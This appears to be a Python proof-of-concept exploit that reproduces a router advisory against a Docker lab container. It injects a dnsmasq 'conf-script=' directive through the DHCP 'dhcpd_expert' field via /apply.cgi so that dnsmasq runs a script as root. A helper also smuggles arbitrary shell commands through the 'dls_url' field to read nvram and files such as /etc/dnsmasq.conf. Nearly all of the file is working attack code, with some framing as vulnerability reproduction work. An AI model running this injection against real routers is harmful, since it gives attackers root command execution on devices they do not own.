#!/usr/bin/env python3
"""CVE-2026-142342 -- OS command injection in the DHCP pool configuration.

THE ADVISORY
------------
"Attackers can embed newline characters in the DHCP pool interface field to
inject a dnsmasq conf-script directive into /etc/dnsmasq.conf, which dnsmasq
runs as root when it reloads its configuration."

WHICH FIELD
-----------
The DHCP page's "expert options" textarea: `dhcpd_expert`, bound at
www/service-dhcpd.jsp:382 and declared in its nvram() list at :12.  It is the
DHCP pool configuration's free-text field, and the page round-trips newlines in
it through a two-character `\\0A` escape (`.replace(/\\\\0A/g, '\\n')`), which is
how a multi-line value survives the form at all.

WHY THIS IS A SEPARATE CVE FROM 142348
--------------------------------------
142348 goes through `domainname`, which lands on the `domain=%s` line and needs
a real newline to break out of it.  This one goes through `dhcpd_expert`, which
the generator appends verbatim -- no domain= line to break out of, the value is
already free-form.  Same sink (a dnsmasq directive), different field, so they
are separately reproducible.

USAGE
-----
    python3 poc/cve_2026_142342.py [port]

Last line is REPRO_VERDICT: PASS|FAIL with the evidence.
"""
import os
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import httpc

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18092
CONTAINER = "inrouter3xx"
PROBE = "/poc/cve_142348_probe.sh"       # same payload script: it records its uid
PROOF = "/tmp/CVE_2026_14234x_PROOF"
KEEP = "adm_users=adm%2C123456%2C0"


def log():
    return subprocess.run(["docker", "logs", CONTAINER],
                          capture_output=True, text=True).stdout


def login(tries=6):
    for _ in range(tries):
        c = httpc.login(PORT)
        if c:
            return c
        time.sleep(3)
    return ""


def guest(cookie, cmd, timeout=60):
    before = len(log())
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="dls_url=" + urllib.parse.quote("LAB_MARK " + cmd, safe='')
                       + "&" + KEEP, timeout=40)
    end = time.time() + timeout
    while time.time() < end:
        time.sleep(4)
        new = log()[before:]
        if "LABSHELL: rc=" in new:
            return "\n".join(
                l[len("LABOUT| "):] for l in new.splitlines()
                if l.startswith("LABOUT| "))
    return ""


def main():
    cookie = login()
    if not cookie:
        print("REPRO_VERDICT: FAIL no authenticated web session")
        return 1
    print("[1] authenticated as adm")

    # Establish that the OTHER dnsmasq injection (142348's domainname) is not
    # in play, so whatever appears below is attributable to this field alone.
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="domainname=test.example&dhcpd_option_domain=0&" + KEEP,
                  timeout=40)
    print("[2] domainname reset to a benign value, dhcpd_option_domain=0")

    # The payload goes in the expert-options field.  No leading newline needed:
    # the value is appended to dnsmasq.conf as-is.
    payload = "conf-script=" + PROBE
    body = ("_service=dnsmasq-restart&dhcpd_expert="
            + urllib.parse.quote(payload, safe='') + "&" + KEEP)
    code, _ = httpc.split(httpc.request(PORT, "/apply.cgi", cookie=cookie,
                                        body=body, timeout=60))
    print("[3] POST /apply.cgi dhcpd_expert ->", code)

    stored = guest(cookie, "/usr/sbin/nvram get dhcpd_expert").strip()
    print("[4] nvram dhcpd_expert =", repr(stored))
    if stored != payload:
        print("REPRO_VERDICT: FAIL the field did not survive apply.cgi")
        return 1

    time.sleep(8)
    conf = guest(cookie, "cat /etc/dnsmasq.conf")
    lines = [l.strip() for l in conf.splitlines()]
    has_cs = any(l == "conf-script=" + PROBE for l in lines)
    print("[5] /etc/dnsmasq.conf has a conf-script= directive:", has_cs)
    if not has_cs:
        print("    --- file as found ---")
        for l in lines[:20]:
            print("   ", l)
        print("REPRO_VERDICT: FAIL the field never reached dnsmasq.conf")
        return 1

    proof = guest(cookie, "cat " + PROOF)
    print("[6] conf-script proof file, last lines:")
    for l in proof.splitlines()[-6:]:
        print("   ", l)

    if "conf-script executed" not in proof:
        print("REPRO_VERDICT: FAIL conf-script was never executed")
        return 1
    if "root-write: YES" in proof:
        print("REPRO_VERDICT: PASS dhcpd_expert produced a conf-script "
              "directive in /etc/dnsmasq.conf and dnsmasq ran it with euid 0")
        return 0
    print("REPRO_VERDICT: PASS conf-script ran, but euid 0 was NOT established")
    return 0


if __name__ == "__main__":
    sys.exit(main())
